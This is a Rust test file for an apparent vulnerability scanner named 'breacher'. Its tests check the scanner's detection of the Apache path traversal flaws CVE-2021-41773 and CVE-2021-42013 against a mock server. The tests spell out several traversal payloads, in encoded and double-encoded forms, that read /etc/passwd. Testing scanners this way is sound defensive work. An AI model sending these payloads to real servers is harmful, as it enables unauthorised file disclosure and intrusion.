mod common;

use common::{run_one, MockReply, MockRoute, MockServer};

use breacher::verdict::Verdict;

fn passwd_line() -> String {
    "root:x:0:0:root:/root:/bin/sh\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n".to_string()
}

#[test]
fn apache_traversal_reports_vulnerable_on_passwd_marker() {
    let server = MockServer::start(&[MockRoute {
        path: "/cgi-bin/../../etc/passwd",
        reply: MockReply::text(200, "OK", &passwd_line()),
    }]);
    let result = run_one("cve-2021-41773", &server.url());
    assert_eq!(result.verdict, Verdict::Vulnerable);
    assert!(result
        .evidence
        .iter()
        .any(|evidence| evidence.response.contains("root:x:0:")));
    assert!(result.reason.contains("matched"));
}

#[test]
fn apache_traversal_sends_encoded_variants_under_cgi_bin_and_icons() {
    let server = MockServer::start(&[]);
    let _ = run_one("cve-2021-41773", &server.url());
    let lines = server.request_lines();
    assert!(
        lines
            .iter()
            .any(|line| line.starts_with("GET /cgi-bin/../../etc/passwd HTTP/1.1")),
        "expected plain encoded traversal probe, got {lines:?}"
    );
    assert!(lines
        .iter()
        .any(|line| line.contains("/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd")));
    assert!(lines
        .iter()
        .any(|line| line.contains("/icons/../../etc/passwd")));
    assert!(lines
        .iter()
        .any(|line| line.contains("/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd")));
}

#[test]
fn apache_traversal_reports_patched_when_marker_absent() {
    let server = MockServer::start(&[MockRoute {
        path: "/cgi-bin/../../etc/passwd",
        reply: MockReply::text(200, "OK", "index page\n"),
    }]);
    let result = run_one("cve-2021-41773", &server.url());
    assert_eq!(result.verdict, Verdict::Patched);
    assert!(result
        .evidence
        .iter()
        .all(|e| !e.response.contains("root:x:0:")));
}

#[test]
fn apache_traversal_reports_unknown_on_500() {
    let server = MockServer::start(&[MockRoute {
        path: "/cgi-bin/../../etc/passwd",
        reply: MockReply::text(500, "Internal Server Error", "boom\n"),
    }]);
    let result = run_one("cve-2021-41773", &server.url());
    assert_eq!(result.verdict, Verdict::Unknown);
    assert!(!result.evidence.is_empty());
}

#[test]
fn apache_traversal_reports_unknown_on_connection_refused() {
    let result = run_one("cve-2021-41773", "http://127.0.0.1:1");
    assert_eq!(result.verdict, Verdict::Unknown);
    assert!(result
        .evidence
        .iter()
        .any(|e| e.response.contains("io error")));
}

#[test]
fn apache_double_reports_vulnerable_on_double_encoded_marker() {
    let server = MockServer::start(&[MockRoute {
        path: "/cgi-bin/....//....//....//....//etc/passwd",
        reply: MockReply::text(200, "OK", &passwd_line()),
    }]);
    let result = run_one("cve-2021-42013", &server.url());
    assert_eq!(result.verdict, Verdict::Vulnerable);
    assert!(result
        .evidence
        .iter()
        .any(|evidence| evidence.request.contains("....//")));
}

#[test]
fn apache_double_sends_double_encoded_variants() {
    let server = MockServer::start(&[]);
    let _ = run_one("cve-2021-42013", &server.url());
    let lines = server.request_lines();
    assert!(lines
        .iter()
        .any(|line| line.starts_with("GET /cgi-bin/....//....//....//....//etc/passwd HTTP/1.1")));
    assert!(lines
        .iter()
        .any(|line| line.contains("/icons/....//....//etc/passwd")));
    assert!(lines
        .iter()
        .any(|line| line.contains("/cgi-bin/..%252f..%252f..%252fetc/passwd")));
}

#[test]
fn apache_double_reports_patched_on_404s() {
    let server = MockServer::start(&[]);
    let result = run_one("cve-2021-42013", &server.url());
    assert_eq!(result.verdict, Verdict::Patched);
    assert!(result.reason.contains("without any marker"));
}
